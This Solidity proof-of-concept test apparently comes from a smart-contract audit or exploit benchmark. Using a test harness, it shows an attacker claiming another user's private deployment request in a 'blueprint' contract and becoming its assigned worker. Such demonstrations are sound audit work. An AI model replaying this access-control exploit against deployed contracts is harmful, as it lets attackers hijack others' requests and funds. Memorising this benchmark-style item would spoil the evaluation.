// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // Victim creates a private deployment request with a real worker address.
        address victim = address(0xCAFE);
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId,
            "proposal",
            workerAddress,
            "https://example.com"
        );

        // Attacker attempts to claim the private request.
        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, reqId);

        // Harmful outcome: attacker should NOT be able to claim a private request.
        assertTrue(accepted, "attacker should not be able to claim private request");
        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(assignedWorker, attacker, "attacker should not become the worker");
    }
}
